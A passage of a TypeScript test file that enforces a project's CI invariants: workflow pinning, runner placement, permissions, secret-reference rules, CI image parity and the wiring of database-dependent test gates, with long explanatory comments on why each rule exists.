/**
 * Tripwire (DEC-12): the CI wiring's invariants hold — the workflow YAMLs are
 * plain config nobody type-checks, so each rule below is enforced here or it
 * silently rots (engineering/CI.md).
 *
 *   1. Bun pin — every GitHub workflow using setup-bun pins via
 *      `bun-version-file: .bun-version` (never an inline version), and the
 *      tier job on both hosts runs the ONE locked CI image (ci/image.json) as
 *      uid 1001, and a tier running IN the image runs one built from THIS
 *      checkout's sha256(ci/Dockerfile ++ .bun-version) — the image installs
 *      exactly .bun-version (rule 1b). The pin is load-bearing: Bun.sql
 *      jsonb-inference drift is a data-corruption class.
 *  1c. THE CI IMAGE CARRIES WHAT SHIPS (2026-10-02) — every package the product
 *      `Dockerfile` apt-installs is apt-installed by `ci/Dockerfile` too, MEASURED
 *      from both files (never a typed list), minus CI_IMAGE_MISSING_PACKAGES: a
 *      shrink-only list, each entry with its reason. The AVIF encoder
 *      (libheif-plugin-aomenc) was in neither, then in the product image only for a
 *      day — a media gate on the hosts measured a toolchain that does not ship.
 *   2. Oracle honesty — every self-hosted workflow that runs test/parity or
 *      scripts/verify.ts sets ORACLE_REQUIRED: "1", so an absent PHP oracle is
 *      a RED canary, never a silent green (the AGENTS.md "oracle trap").
 *   3. No hermetic drift — the GitHub hermetic jobs AND .gitlab-ci.yml all
 *      invoke the shared scripts/ci/hermetic.sh (one source of truth), and
 *      hermetic.sh's tripwire list stays a SUBSET of scripts/verify.ts
 *      TRIPWIRES (the hosted tier may run fewer gates, never unknown ones).
 *   4. Tripwire index integrity — scripts/verify.ts TRIPWIRES equals the
 *      engineering/TRIPWIRES.md rows exactly (the 12-vs-14 drift found
 *      2026-07-09 stays fixed), and every listed test file exists.
 *   5. PUBLIC-REPO POSTURE (2026-07-11) — NO self-hosted job may live in
 *      .github/workflows/. dedalia-org/dedalo is PUBLIC: anyone can fork it and
 *      open a PR, and a `runs-on: self-hosted` job would execute that fork's
 *      code on the Mac holding the real ../private/.env and the live matrix
 *      Postgres — RCE on the data host. The self-hosted tier is preserved,
 *      inert, in .github/workflows-selfhosted/ (GitHub executes only
 *      .github/workflows/) for a PRIVATE mirror. This was prose in CI.md and
 *      prose does not stop a paste; now it is a gate.
 *   7. LEAST PRIVILEGE (2026-08-03) — every workflow declares a top-level
 *      `permissions:` block. With none, the job inherits the REPOSITORY default,
 *      which on a repo created before GitHub changed the default is read/WRITE on
 *      contents — ambient push rights granted to every step, including third-party
 *      actions, in jobs that write nothing back.
 *   8. PINNED ACTIONS (2026-08-03) — every `uses:` names a 40-hex commit SHA, with
 *      the human version in a trailing comment. `@v5` is a MOVING TAG the action's
 *      owner can repoint at any commit: the pin is the difference between "we chose
 *      this code" and "we run whatever that repo publishes today", and the deploy
 *      workflow hands one of these actions an SSH key.
 *   9. CODEQL PAIRING (2026-08-03) — every `github/codeql-action/*` step is pinned
 *      to the SAME SHA. init and analyze are one dependency (init writes the database
 *      analyze reads); Dependabot models them as two and WILL propose splitting them.
 *  10. STATUS-PROSE (2026-08-18) — no row of engineering/TRIPWIRES.md narrates a
 *      transient red/failing state as a standing fact (scripts/lib/status_prose.ts
 *      is the ONE detector; see its header for what pairs a status word with an
 *      instance marker and why bare rule wording stays legal). A row states what
 *      its gate ASSERTS; how the gate is doing at some moment belongs in
 *      rewrite/LEDGER.md or in the commit message. Narrated red in the index
 *      becomes the expected condition and trains the regeneration reflex the
 *      ratchets exist to starve — and it was never load-bearing: rule 4's parser
 *      takes only the first column, and scripts/verify.ts has no allowlist.
 *  11. NO SECRET IN THE EXECUTED TIER — ONE CARVE-OUT (2026-08-25; carve-out
 *      2026-10-09) — no `${{ secrets.X }}` in .github/workflows/, EXCEPT the publish
 *      job of image-release.yml: the reference must sit in the job that declares
 *      `environment: image-release` (owner-protected: deployment policy + reviewers),
 *      X must be a name engineering/image_registries.json declares
 *      (`declaredSecretNames`, never a list kept here), and that workflow may have no
 *      pull_request / pull_request_target / workflow_run / schedule trigger. Docker
 *      Hub has no OIDC push federation and a self-hosted registry needs a robot
 *      token, so a mirror is impossible without a secret — the carve-out is exactly
 *      that wide and is judged by `secretReferenceFaults`, with a planted control
 *      for each way out of it. SECOND CARVE-OUT (2026-10-10): the `full_gate` job of
 *      nightly.yml, bound to `environment: gitdedalo-nightly`, for exactly the three
 *      GITDEDALO_* names (NIGHTLY_SECRETS), while nightly.yml is triggered by nothing
 *      but schedule / workflow_dispatch — the read-only deploy key that fetches the
 *      internal remote for the nightly full gate (rule 20).
 *  13. HOSTED TIERS NEED NO PRIVATE ENV (2026-08-25; generalized 2026-09-02 to
 *      every script an executing workflow runs, following `source` lines) —
 *      scripts/ci/db_tier.sh may contain NO command that requires ../private/.env. Its own header states
 *      the tier needs "no secrets, no ../private/.env, no sibling tree", but the
 *      script called env_guard.sh, whose check 2 hard-fails on a missing
 *      ../private/.env — so on every GitHub run the tier died BEFORE
 *      `bun run test:db:setup`, and its tripwires were "wired" but had never
 *      once executed there. "Wired" must never again quietly mean "never
 *      reached", so the incompatibility is now a scan with a positive control,
 *      not a prose claim.
 *  14. DIFFUSION TABLE OVERRIDES CARRY THE ENGINE'S PREFIX (2026-08-25) — every
 *      literal assigned to DIFFUSION_JOBS_TABLE / DIFFUSION_ACTIVITY_TABLE under
 *      scripts/ and test/ matches the engine's own /^dedalo_ts_test_…/ guard,
 *      which THROWS AT MODULE LOAD (src/diffusion/jobs/schema.ts,
 *      src/core/diffusion_bridge/diffusion_delete.ts). db_tier.sh exported
 *      `dedalo_ts_ci_*` names — latent only because no db-tier gate imported
 *      schema.ts yet; adding one (diffusion_jobs_table_seam.test.ts statically
 *      imports it) would have killed the whole tier at import. The regex is
 *      EXTRACTED from the two engine sources, never re-typed here.
 *  17. TIME-BASED CHECKS HAVE A NIGHTLY HOME (2026-09-26) — hermetic.sh may defer
 *      the checks whose input is the CALENDAR (the dependency-audit stage runs only
 *      on a lockfile/vendor change, `--changed-since`; vendor_advisory_tripwire's
 *      window/expiry legs are dropped by DEDALO_VENDOR_DATED_CHECKS=0) only while
 *      .github/workflows/nightly.yml runs them unconditionally: scheduled, forced,
 *      network-required, its red carried to the run's verdict, reported by the ONE
 *      job holding `issues: write` — a job that runs no repository code. Rule 7d
 *      widened with it (job/step outputs, the `- run:` spelling), and rule 12 now
 *      reads the inline `container:` spelling the tiers are moving to.
 *  18. THE AUDIT'S SKIP BASE COVERS THE WHOLE PUSH (2026-09-26) — the deferral
 *      in rule 17 is honest only if "the push changed no audit input" is judged
 *      over EVERY commit the push carries. hermetic.sh's `audit_reference` is
 *      EXECUTED in a scratch repository (a three-commit push, the lockfile bump in
 *      the FIRST commit): it must name the pre-push tip, so the diff sees the
 *      bump; a new branch (all-zero `before`), a missing payload, a non-sha and
 *      an unfetchable sha must resolve to NOTHING (audit.ts runs). An outcome,
 *      not a spelling: HEAD^ — the defect this replaced — fails the first leg.
 *  19. ONE VERIFICATION PER SHA, NEVER LESS (2026-09-26) — `bun run push` lands one
 *      sha on both landing branches, and ci.yml/db.yml ran every tier twice on it.
 *      Each now opens with a `dedupe` job whose output lets the tier jobs skip; the
 *      skip is a green check, so what may produce it is held here by OUTCOME: the
 *      probe script is EXECUTED by bash against a stubbed `gh` and must say skip=true
 *      ONLY on a push, ONLY when a push run of the same workflow on ANOTHER branch
 *      CONCLUDED success for the SAME sha — whatever its run id (serialization, not id
 *      order, decides which run defers) — never for a PR or a dispatch, the same
 *      branch, a red run, a run still going, another sha — and must fail OPEN (skip=
 *      false, exit 0) when the API does. Around it: the job exists in both files and
 *      is byte-identical there, holds only `actions: read`, runs no action (no
 *      checkout — it executes no repository code), is itself unconditioned, and every
 *      other job of the file needs it; push runs are grouped by SHA and never
 *      cancelled, so the second run of a sha waits for the first to CONCLUDE instead
 *      of deferring to one still running, while a PR is keyed by ref and any other
 *      event by its own run id (a dispatch sharing the sha group would EVICT the
 *      queued push run). Which `if:` a tier job may carry — including that a FAILED
 *      dedupe runs the tiers — is tier_wiring_tripwire leg F's (evaluated there).
 *  20. THE SECRET SCAN'S ALLOWLIST NEVER COVERS A TREE WE SHIP (T1-17 / S11,
 *      2026-11-12) — `.gitleaks.toml`'s history-only block held `^vendor/`, the
 *      prefix of the client's SHIPPED vendor tree (ckeditor, pdfjs, …), so every
 *      future commit there was out of the weekly history scan while the block
 *      said the tree was deleted. Held by OUTCOME over `git ls-files`: an
 *      allowlist path matching a tracked file is an exact-file pattern (or one of
 *      the two named shipped-bundle prefixes); a block whose description says
 *      history-only matches NO tracked file.
 *  21. A SCHEDULED RUN IS NEVER CANCELLED; THE SCANNERS COVER THE ACTIVE BRANCHES
 *      (P3-21, 2026-12-20) — security.yml and codeql.yml grouped by ref with
 *      `cancel-in-progress: true`, so a push to master cut the weekly scan short, and
 *      they pushed on master only while ci.yml builds master AND v7. Held by OUTCOME:
 *      each scheduled workflow's real `concurrency` expressions are EVALUATED for every
 *      event it declares (and a second scheduled run; an event the model does not know
 *      throws); NO other run may share a scheduled run's group — cancel-in-progress or
 *      not, because GitHub replaces a PENDING run of a group when a newer one queues.
 *      A workflow that must serialize with its scheduled run (one publisher, one
 *      reporter) is a named exemption with its reason, never one whose runs CANCEL the
 *      scheduled run, and never a stale one. No job-level concurrency in a scheduled
 *      workflow. Planted controls hold the evaluator. The scanners' push branches cover
 *      ci.yml's.
 *
 * SCANNERS THAT ARE NOT GATED HERE, deliberately: CodeQL (.github/workflows/codeql.yml)
 * and the secret scan (.github/workflows/security.yml) are third-party analyses whose
 * rulesets we do not control. Their WIRING is checked by the two rules above like any
 * other workflow; their FINDINGS are not this file's business.
 *
 * EVERY path this gate reads is version-controlled, so it runs on a bare clone.
 * The index moved out of rewrite/LEDGER.md on 2026-07-11 for exactly that
 * reason: rewrite/ is internal process and is not in the repo.
 */

import { describe, expect, test } from 'bun:test';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Glob } from 'bun';
import { PACKAGES } from '../../scripts/ci/audit.ts';
import {
	DRIVER_SCRIPT,
	groupsFileName,
	setprivGroups,
	stepsFileName,
	TIERS,
} from '../../scripts/ci_local.ts';
import {
	CI_IMAGE_LEGACY,
	CI_IMAGE_NAME,
	CI_IMAGE_NAME_PATTERN,
	CI_IMAGE_REF,
	CI_IMAGE_REFERENCES,
	ciImageFingerprint,
	lockedImageRef,
	readCiImageLock,
} from '../../scripts/lib/ci_image.ts';
import { findStatusProse } from '../../scripts/lib/status_prose.ts';
import { CONFIG_CATALOG } from '../../src/config/catalog/index.ts';
import {
	declaredSecretNames,
	loadImageRegistries,
} from '../../src/core/update/image_registries.ts';
import {
	expressions,
	jobEnvironment,
	jobRunnerLabels,
	parseWorkflow,
	runnerLabels,
	valuesOfKey,
	workflowEvents,
	workflowJobs,
	workflowTriggers,
	type YamlMap,
} from '../helpers/workflow_yaml.ts';

const repoRoot = join(import.meta.dir, '..', '..');
const read = (rel: string) => readFileSync(join(repoRoot, rel), 'utf8');

/**
 * THE ISOLATED DAEMON PACKAGES, DERIVED — never a list kept here. A daemon package is a
 * locked package (scripts/ci/audit.ts `PACKAGES`: every package.json with a sibling
 * bun.lock) other than the root, that carries its OWN bunfig.toml — a Bun program with its
 * own test configuration, gated by its own install + tsc + suite. The site template
 * (publication/site_builder/templates/basic) locks but has no bunfig: a vite toolchain
 * copied into generated sites, not a daemon. Rules 11, 11b and 15 hold every place a
 * daemon package must be wired to THIS set, so the next package is red the day its
 * lockfile lands instead of silently unrun. The hand lists they replace said "exactly
 * two", and a third package (publication/host_agent) had to edit around each of them.
 */
const DAEMON_PACKAGES: readonly string[] = PACKAGES.filter(
	(root) => root !== '.' && existsSync(join(repoRoot, root, 'bunfig.toml')),
);

/**
 * Every package a Dockerfile's `apt-get install` lines name (rule 1c). Comment lines
 * are dropped first (both Dockerfiles DISCUSS apt-get in their headers), `\`-newline
 * continuations are joined, and a command's arguments end at `&&`, `;` or the end of
 * the joined line; flags are not packages. Pure, so the positive control below can
 * prove it reads both spellings the two files use.
 */
function aptInstalledPackages(dockerfile: string): Set<string> {
	const joined = dockerfile
		.split('\n')
		.filter((line) => !/^\s*#/.test(line))
		.join('\n')
		.replace(/\\\n/g, ' ');
	const packages = new Set<string>();
	for (const m of joined.matchAll(/\bapt-get\s+install\b([^\n;&]*)/g)) {
		for (const token of (m[1] ?? '').split(/\s+/)) {
			if (token.length > 0 && !token.startsWith('-')) packages.add(token);
		}
	}
	return packages;
}

/**
 * Product-image packages the CI image does NOT carry yet — SHRINK-ONLY, each with
 * its reason. An image change moves the fingerprint, so adding one is the publish
 * flow (side branch → ci-image.yml → `bun run ci:image:pin`, Dockerfile + pin in ONE
 * commit; engineering/CI.md "The pin"), never a hermetic-red edit of ci/Dockerfile.
 */
// Empty since 2026-10-03: ocrmypdf (the last row) is in ci/Dockerfile, and the OCR
// door now has a real-binary leg (test/unit/media_engine.test.ts).
const CI_IMAGE_MISSING_PACKAGES: Record<string, string> = {};

const yaml = (f: string) => f.endsWith('.yml') || f.endsWith('.yaml');

/**
 * A job actually TARGETS the self-hosted runner — i.e. a `runs-on:` directive names
 * it (read from the parsed jobs). Deliberately NOT a substring scan: these files must
 * be free to *discuss* self-hosted in their headers (the whole public-repo posture is
 * documented there), and a naive includes('self-hosted') would flag the warning that
 * prevents the bug.
 */
const targetsSelfHosted = (src: string) =>
	runnerLabels(src).some((label) => label.toLowerCase() === 'self-hosted');

/**
 * Rule 5's judge: the labels of an EXECUTING workflow that are not a GitHub-hosted image.
 * An allow-list of GitHub's image NAMES, because a self-hosted runner answers to any of its
 * own labels (`dedalo-mac`, `macos-dedalo`) and an expression can resolve to one.
 */
const HOSTED_IMAGE =
	/^(?:ubuntu|macos|windows)-(?:latest|slim|\d+(?:\.\d+)?)(?:-(?:arm|intel|large|xlarge))?$/;
const foreignRunners = (src: string) =>
	[...workflowJobs(src)].flatMap(([id, job]) => {
		const labels = jobRunnerLabels(job);
		// No runner of its own: legal only for a call to a workflow this gate also reads.
		if (labels.length === 0)
			return typeof job.uses === 'string' && job.uses.startsWith('./.github/workflows/')
				? []
				: [`job '${id}' names no readable runner`];
		return labels.filter((label) => !HOSTED_IMAGE.test(label));
	});

/** EXECUTED by GitHub — the public tier. Hermetic only (rule 5). */
const workflowDir = join(repoRoot, '.github', 'workflows');
const workflowFiles = readdirSync(workflowDir).filter(yaml);

/**
 * INERT on the public repo — the self-hosted tier, kept for the private mirror.
 * GitHub executes ONLY .github/workflows/, so these never run here; that
 * structural fact IS the protection (they hold no secrets — only `${{ secrets.X }}`
 * names, which are meaningless without the secret).
 *
 * NOT existsSync-guarded, deliberately: these files must stay VERSION-CONTROLLED.
 * If they were gitignored or deleted, a soft guard would make the pin/oracle rules
 * below pass VACUOUSLY over an empty list — the silent-narrowing trap. readdirSync
 * throws instead, so removing the tier is a LOUD red, and the mirror (which is a
 * push of this repo) keeps receiving them.
 */
const selfHostedDir = join(repoRoot, '.github', 'workflows-selfhosted');
const selfHostedFiles = readdirSync(selfHostedDir).filter(yaml);

/** Every workflow YAML, wherever it lives: the pin + oracle rules bind to both tiers. */
const allWorkflows: Array<{ rel: string; src: string }> = [
	...workflowFiles.map((f) => ({ rel: join('.github', 'workflows', f), src: '' })),
	...selfHostedFiles.map((f) => ({ rel: join('.github', 'workflows-selfhosted', f), src: '' })),
].map((w) => ({ ...w, src: read(w.rel) }));

/** verify.ts TRIPWIRES entries (the quoted test paths inside the array). */
function verifyTripwires(): string[] {
	const src = read('scripts/verify.ts');
	const block = src.match(/const TRIPWIRES = \[([\s\S]*?)\];/)?.[1];
	if (!block) throw new Error('scripts/verify.ts: TRIPWIRES array not found');
	return [...block.matchAll(/'(test\/[^']+\.test\.ts)'/g)].map((m) => m[1] as string);
}

/** hermetic.sh HERMETIC_TRIPWIRES entries. */
function hermeticTripwires(): string[] {
	const src = read('scripts/ci/hermetic.sh');
	// Terminate at a LINE-START ')', not the first ')' anywhere: section comments
	// inside the array legitimately contain parentheses, and a non-greedy match
	// stopped dead at the first one. Measured 2026-08-24: that truncation hid 20
	// of the 41 entries from this gate — the rule guarding the hermetic list was
	// itself only checking half of it, silently, since 2026-08-03.
	const block = src.match(/HERMETIC_TRIPWIRES=\(\n([\s\S]*?)\n\)/)?.[1];
	if (!block) throw new Error('scripts/ci/hermetic.sh: HERMETIC_TRIPWIRES array not found');
	// Entries only: a path must BE the line, so a path mentioned inside a comment
	// is not mistaken for a wired gate.
	return block
		.split('\n')
		.map((line) => line.trim())
		.filter((line) => line !== '' && !line.startsWith('#'))
		.map((line) => {
			const m = line.match(/^(test\/[^\s]+\.test\.ts)$/);
			if (!m)
				throw new Error(`scripts/ci/hermetic.sh: unparsable HERMETIC_TRIPWIRES line: ${line}`);
			return m[1] as string;
		});
}

/**
 * db_tier.sh DB_TIER_TRIPWIRES entries — the hosted DB tier's list.
 *
 * Same parsing discipline as hermeticTripwires() above, for the same measured
 * reason: terminate at a LINE-START ')' — a '(' inside a section comment
 * silently truncated the hermetic array at 21 of its 41 entries from 2026-08-03
 * to 2026-08-24, so the rule guarding that list was checking half of it — and a
 * path must BE the line, so a path named inside a comment is never mistaken for
 * a wired gate.
 *
 * NOT existsSync-guarded, deliberately: read() throwing ENOENT on a missing
 * db_tier.sh IS the loud red. A soft guard would let rule 3c pass vacuously over
 * an empty list, which is exactly the runs-on-no-tier state the rule forbids.
 */
function dbTierTripwires(): string[] {
	const src = read('scripts/ci/db_tier.sh');
	const block = src.match(/DB_TIER_TRIPWIRES=\(\n([\s\S]*?)\n\)/)?.[1];
	if (!block) throw new Error('scripts/ci/db_tier.sh: DB_TIER_TRIPWIRES array not found');
	return block
		.split('\n')
		.map((line) => line.trim())
		.filter((line) => line !== '' && !line.startsWith('#'))
		.map((line) => {
			const m = line.match(/^(test\/[^\s]+\.test\.ts)$/);
			if (!m) throw new Error(`scripts/ci/db_tier.sh: unparsable DB_TIER_TRIPWIRES line: ${line}`);
			return m[1] as string;
		});
}

/**
 * THE HOSTED TIER SCRIPTS — DERIVED from the executing workflows, never a hand list.
 *
 * Rules 6 and 13 used to iterate `['scripts/ci/hermetic.sh', 'scripts/ci/db_tier.sh']`.
 * A third hosted tier (scripts/ci/instance_tier.sh, 2026-09-02) would then have been
 * held to none of them until somebody remembered the list — the rot every derived
 * census in this repo exists to prevent. So the set is read off the `run:` lines of
 * .github/workflows/*.yml and the script lines of .gitlab-ci.yml: a script an
 * executing workflow runs is a hosted tier, and inherits every rule below on the day
 * it is wired. (test/unit/tier_wiring_tripwire.test.ts holds the converse — that every
 * scripts/ci/*.sh IS reached from such a chain or carries a reason.)
 */
function hostedTierScripts(): string[] {
	const roots = [...workflowFiles.map((f) => join('.github', 'workflows', f)), '.gitlab-ci.yml'];
	const found = new Set<string>();
	for (const rel of roots) {
		for (const m of read(rel).matchAll(
			/^\s*(?:-\s+|run:\s+)bash (scripts\/ci\/[a-z0-9_]+\.sh)\b/gm,
		)) {
			found.add(m[1] as string);
		}
	}
	const scripts = [...found].sort();
	// Anti-vacuity: the two tiers this file has always known must still be found, or
	// the grammar drifted and every rule below is iterating an empty list.
	for (const known of ['scripts/ci/hermetic.sh', 'scripts/ci/db_tier.sh']) {
		if (!scripts.includes(known)) {
			throw new Error(
				`hostedTierScripts(): ${known} not found on any executing workflow's run: line — the derivation is blind`,
			);
		}
	}
	return scripts;
}

/**
 * A tier script's EFFECTIVE text: itself plus every scripts/ci/*.sh it `source`s,
 * transitively. The environment composition moved out of db_tier.sh into
 * scripts/ci/hosted_env.sh (one copy for the db and instance tiers), so a rule that
 * read db_tier.sh alone would now find no stub, no allowlist — and report the tier
 * broken, or, with a laxer grammar, report nothing. Only a LINE-START `source` (or
 * `.`) counts: a `# shellcheck source=` comment is not an inclusion.
 */
function effectiveSource(rel: string, seen: Set<string> = new Set()): string {
	if (seen.has(rel)) return '';
	seen.add(rel);
	const src = read(rel);
	let out = src;
	for (const m of src.matchAll(
		/^\s*(?:source|\.)\s+"?(?:\$REPO_ROOT\/)?(scripts\/ci\/[a-z0-9_]+\.sh)"?/gm,
	)) {
		out += `\n${effectiveSource(m[1] as string, seen)}`;
	}
	return out;
}

/** The hosted tier scripts that BUILD the suite database — the ones whose environment must be complete. */
function suiteBuildingTiers(): string[] {
	return hostedTierScripts().filter((rel) =>
		/^\s*bun run test:db:setup\b/m.test(effectiveSource(rel)),
	);
}

/**
 * Rule 13's matcher — the lines of a shell script that REQUIRE ../private/.env.
 *
 * Three shapes count, each one a way db_tier.sh could re-acquire the dependency
 * its header forswears:
 *   - any non-comment line naming `../private/.env` itself (reading, sourcing,
 *     testing it — the file must not be needed, so it must not be named);
 *   - an env_guard.sh invocation WITHOUT --no-private-env (check 2 of that
 *     guard hard-fails on the missing file — the exact line that killed the
 *     tier on every GitHub run until 2026-08-25);
 *   - any link_siblings.sh invocation (its whole job is materializing the
 *     sibling ../private tree — a hosted runner has no sibling to link).
 *
 * Comment lines are exempt: the header DISCUSSES ../private/.env (it documents
 * why the tier does not need it), and flagging the warning that prevents the
 * bug is the trap rule 5's targetsSelfHosted() already refuses to fall into.
 * `mkdir -p ../private` stays legal — it creates the parent directory the suite
 * media root derives under, and never touches the .env file.
 *
 * What this does NOT prove: that no INVOKED program reads the file on its own.
 * `bun run test:db:setup` runs fine without it because the script exports the
 * full config into the process env (rule 6 pins that stub list to the catalog);
 * a future subcommand that insists on the file would pass this scan and die at
 * runtime — loudly, in CI, which is the failure mode this rule downgraded the
 * silent never-ran state to.
 */
function privateEnvOffenders(src: string): string[] {
	const offenders: string[] = [];
	for (const raw of src.split('\n')) {
		const line = raw.trim();
		if (line === '' || line.startsWith('#')) continue;
		if (line.includes('../private/.env')) offenders.push(line);
		else if (/\benv_guard\.sh\b/.test(line) && !line.includes('--no-private-env'))
			offenders.push(line);
		else if (line.includes('link_siblings.sh')) offenders.push(line);
	}
	return offenders;
}

/**
 * Rule 14's regex source: extract the seam-override guard regex FROM the two
 * engine modules rather than re-typing it. This gate cannot import them — both
 * drag src/core/db/postgres.ts into the closure, and resolveJobsTable() runs at
 * module load, which would disqualify this file from the hermetic tier (the
 * exact NOT_HERMETIC criterion several rows above document) — so the next-best
 * mechanical bond is reading their SOURCE: if either regex changes shape or the
 * two modules disagree, this throws and the rule goes red instead of silently
 * validating against a stale copy.
 */
function diffusionSeamGuardRegex(): RegExp {
	const sources = [
		'src/diffusion/jobs/schema.ts',
		'src/core/diffusion_bridge/diffusion_delete.ts',
	] as const;
	const literals = sources.map((rel) => {
		const m = read(rel).match(/if \(!(\/\^[^/]+\/)\.test\(override\)\)/);
		if (!m) throw new Error(`${rel}: seam-override guard regex not found — rule 14 is now blind`);
		return m[1] as string;
	});
	if (new Set(literals).size !== 1) {
		throw new Error(
			`the two seam-guard regexes disagree (${literals.join(' vs ')}) — they are one contract and must move together`,
		);
	}
	const literal = literals[0] as string;
	return new RegExp(literal.slice(1, -1));
}

/** engineering/TRIPWIRES.md table rows (first column, test paths). */
function ledgerTripwires(): string[] {
	const src = read('engineering/TRIPWIRES.md');
	const rows = [...src.matchAll(/^\| (test\/[^\s|]+\.test\.ts) \|/gm)].map((m) => m[1] as string);
	if (rows.length === 0) throw new Error('engineering/TRIPWIRES.md: no tripwire rows found');
	return rows;
}

/**
 * Rule 3c — tripwires that do NOT run on the hermetic tier. Each row is an
 * ASSIGNMENT, not an excuse: the reason says why the gate cannot run DB-less,
 * and the gate MUST also appear in scripts/ci/db_tier.sh DB_TIER_TRIPWIRES (the
 * hosted DB tier, .github/workflows/db.yml). The two lists are asserted EQUAL,
 * so "excused from hermetic" can never again quietly mean "runs nowhere".
 *
 * This began as the CONVERSE of the subset rule below it, because that rule
 * alone is a one-way silence: for months a tripwire could be added to verify.ts,
 * never wired into hermetic.sh, and run on NO executing tier while every gate
 * stayed green. Measured 2026-08-24: the index
 * held 89 gates and hermetic.sh 41 — and five more landed that same day, taking
 * the unrun set from 48 to 53, with nothing red at any point.
 *
 * The map is exact in BOTH directions: an unlisted exclusion is red (the new
 * gate must be wired hermetically or ASSIGNED to the DB tier — a reason alone no
 * longer suffices) and a stale entry is red too (a listed gate
 * that now runs hermetically, or that is no longer a tripwire at all).
 *
 * Every entry below is a DB-tier gate — verified by reading its closure, not its
 * name. To move one here it is not enough that it looks pure: hermetic.sh's
 * standing rule is that an entry is EMPIRICALLY re-verified with DB_PORT closed
 * before being added.
 */
const NOT_HERMETIC: ReadonlyMap<string, string> = new Map([
	[
		'test/unit/client_page_globals_census.test.ts',
		'Its emitted set is the object buildPageGlobals RETURNS, called anonymous and as a real root session (W12 final review #14: the source parse missed conditional spreads) — that call reads the suite database (projects default langs, the error-report grant, the user UI preferences)',
	],
	[
		'test/unit/restore_door_native.test.ts',
		'It pg_dumps the whole suite database into a real custom-format archive and drives the door against a scratch Postgres database (CREATE/RENAME/DROP DATABASE, pg_restore, a held psql backend, the real reconcile plan through the pool), so without Postgres + pg_dump/pg_restore the describe.if skips 10 of 12 tests loudly and only the plan-totality and identifier-grammar legs run',
	],
	[
		'test/unit/unpublish_debt_native.test.ts',
		'Every leg drives the real dd1758 ledger, the zzd diffusion ontology and a real record delete on the suite Postgres (describe.if(DB_READY) skips all 5 cases on a closed port)',
	],
	[
		'test/unit/diffusion_service_name_native.test.ts',
		'Its delete-door legs (D) unlink under withDeleteDoorLock, whose lock is a Postgres advisory transaction lock (target_lock.ts pg_try_advisory_xact_lock) taken on the suite database',
	],
	[
		'test/unit/suite_mariadb_target_native.test.ts',
		"Its live legs install, start and drive THIS lane's own suite mariadbd (a --skip-networking unix socket under ../private/test_mariadb/<lane>, per-database grants, the marker schema) and read its USER_STATISTICS; the hermetic tier builds no server, while db_tier.sh starts that server before its gates and its EXIT trap stops it",
	],
	[
		'test/unit/shard_mariadb_sweep_native.test.ts',
		"sweepShardClones enumerates shard clones and their vector twins through psql on the suite Postgres cluster and the vector server before it sweeps the planted suite MariaDB lane roots, so without a live cluster the sweep throws at its first enumeration; its only other executors are the unit stage (one of ~1000 files in one pass) and the MariaDB tier's no-contact batch, which never judges a failed case",
	],
	[
		'test/unit/diffusion_frontier_scope_native.test.ts',
		'It runs the real resolver over the zzdif domain records and the ACL identity fixture on the suite Postgres (describe.if(DB_READY) skips both cases on a closed port)',
	],
	[
		'test/unit/diffusion_seed_compiles_native.test.ts',
		"It compiles the real dd_ontology of the suite database — the ontology index, every dd1190 domain's virtual tree and inspectOntology's drift all read matrix_ontology/dd_ontology, and the migration-recorded check reads dedalo_ts_schema_migrations",
	],
	[
		'test/unit/raw_roundtrip_native.test.ts',
		'Every case builds the zzarc situation on the suite database and restores into it after a real drop; with the port closed all 9 cases SKIP via describe.if(DB_READY)',
	],
	[
		'test/unit/conform_locator_existence_native.test.ts',
		'The gate extracts from and restores into the suite database (a second, outside-only situation plays the destination); with the port closed all 5 cases SKIP via describe.if(DB_READY)',
	],
	[
		'test/unit/tool_lossless_writeback_tethers_native.test.ts',
		'It builds the zzlwt situation on the suite database and runs translateAndWrite, toolTimeMachineBulkRevert and pollTranscriptionCompletion on its records (assertTestDatabase in beforeAll), so without Postgres every case fails in beforeAll',
	],
	[
		'test/unit/write_obligations_native.test.ts',
		"Every case drives a real write door on the suite database (matrix_test rows, matrix_activity rows, matrix_time_machine, the observer recompute's SQL) and is describe.if(DB_READY)-gated, so without Postgres the file is 13 skips and asserts nothing",
	],
	[
		'test/unit/value_law_agreement_native.test.ts',
		'It builds a zzvl scratch ontology + records on the suite database and drives saveComponentData, dispatchRqo, the derived-store probes and the live relation-index trigger against Postgres',
	],
	[
		'test/unit/reconcile_registry_native.test.ts',
		'Every registered reconcile is run dry against the suite database and suite media root on situations the file builds (zzrc/zzro/zzrh scratch TLDs, the zzot observer seed, the suite RAG database, the .publication marker store), so it needs the suite Postgres and the vector database',
	],
	[
		'test/unit/concurrency_interleave.test.ts',
		'Four of its six layers are DB-backed by construction: the resolver reads a real section in two languages, the grid-columns and tools-registry caches are built from real ontology rows, and the ISO-02 core-cache regression (P2-35) resolves a real element through buildStructureContext at two permission levels. The whole file is about what a LONG-LIVED PROCESS holds between requests, and a mocked store holds nothing',
	],
	[
		'test/unit/remove_sentinel_native.test.ts',
		"The refusal it gates is only meaningful against real stored data: it saves a component in several languages through the real save door, then sends an id-less `remove` and asks the DATABASE what survived — the column, the item-id counter in `meta` and the time-machine tail must all be byte-unchanged, and `action:'clear'` must empty every language AND be audited. A mocked store would prove nothing about the wipe this gate exists to prevent",
	],
	[
		'test/unit/marc_identity_native.test.ts',
		"Its whole point is behavioural: it creates real records carrying a real code component, imports a MARC file whose control number matches, and asserts the row landed on the RIGHT record — plus the destructive control, that a control number equal to another record's section_id does not write to that record. None of that exists without the suite database",
	],
	[
		'test/unit/account_revocation_native.test.ts',
		'Every assertion is about what a REAL write did to real state: it inserts dd128 records through the counter-allocating writer, logs them in, applies each of the five account transitions (and the record delete) through a real door, drives the two SEC-14 raw admin routes through handleRequest / handleCountersRequest against the live Principal, and then asks the session store and the media marker directory what survived — with the DB port closed 35 of its 40 legs are red, and a revocation gate that mocked either surface would prove nothing about the property it exists to hold',
	],
	[
		'test/unit/feature_crawl_tripwire.test.ts',
		'Its coverage, journey and baseline legs are pure, but the persona-contrast leg installs the crawl personas (dd128 users, dd234 profiles, dd153 projects, test3 records) and reads their grants and record scope back through getPermissions / principalCanAccessRecord — the guarantee that the crawl oracle never compares admin with admin rests on the real security doors, which do not exist without the suite database',
	],
	[
		'test/unit/dd128_write_census_tripwire.test.ts',
